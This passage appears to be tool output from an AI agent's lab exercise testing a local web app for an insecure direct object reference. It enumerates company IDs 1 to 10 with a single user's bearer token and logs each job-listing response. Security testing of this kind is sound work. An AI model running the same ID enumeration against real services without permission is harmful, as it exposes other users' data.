Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3251064024.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 626

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 3</h2>
<ul class="list-group">
    
    <li class="list-group-item">
        <p>company3 Job 1:company3 Job 1 Description</p>
    </li>
    
    <li class="list-group-item">
        <p>company3 Job 2:company3 Job 2 Description</p>
    </li>
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #4 ---
URL: http://127.0.0.1:8000/company/4/jobs
Path: /company/4/jobs
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 31ms
request #4 packet (preview):
GET /company/4/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-946903177.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 416

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 4</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #5 ---
URL: http://127.0.0.1:8000/company/5/jobs
Path: /company/5/jobs
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 45ms
request #5 packet (preview):
GET /company/5/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3325573734.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 416

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 5</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #6 ---
URL: http://127.0.0.1:8000/company/6/jobs
Path: /company/6/jobs
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 28ms
request #6 packet (preview):
GET /company/6/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1366131323.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 416

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 6</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #7 ---
URL: http://127.0.0.1:8000/company/7/jobs
Path: /company/7/jobs
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 27ms
request #7 packet (preview):
GET /company/7/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3450312478.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 416

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 7</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #8 ---
URL: http://127.0.0.1:8000/company/8/jobs
Path: /company/8/jobs
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 23ms
request #8 packet (preview):
GET /company/8/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3051324338.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 416

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 8</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #9 ---
URL: http://127.0.0.1:8000/company/9/jobs
Path: /company/9/jobs
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 20ms
request #9 packet (preview):
GET /company/9/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-425685872.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 416

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 9</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #10 ---
URL: http://127.0.0.1:8000/company/10/jobs
Path: /company/10/jobs
HTTPS: false
Status: 200
Size: 417 bytes
Duration: 15ms
request #10 packet (preview):
GET /company/10/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-141093493.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 417

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 10</h2>
<ul class="list-group">
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /company/1/jobs | 200 | 610 | 20ms | 
2 | /company/2/jobs | 200 | 739 | 39ms | 
3 | /company/3/jobs | 200 | 626 | 26ms | 
4 | /company/4/jobs | 200 | 416 | 31ms | 
5 | /company/5/jobs | 200 | 416 | 45ms | 
6 | /company/6/jobs | 200 | 416 | 28ms | 
7 | /company/7/jobs | 200 | 416 | 27ms | 
8 | /company/8/jobs | 200 | 416 | 23ms | 
9 | /company/9/jobs | 200 | 416 | 20ms | 
10 | /company/10/jobs | 200 | 417 | 15ms | 

[info] multi-packet summary: requests=10, sent=10, responses=10, filtered=0, errors=0, status=map[200:10]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1471_session_20261204_5e15f/task_react-http1270018000a_simple_idor_vu-3MrB7zEX/tool_calls/5_do_http_request_idor_company_jobs_enum/manifest.json)
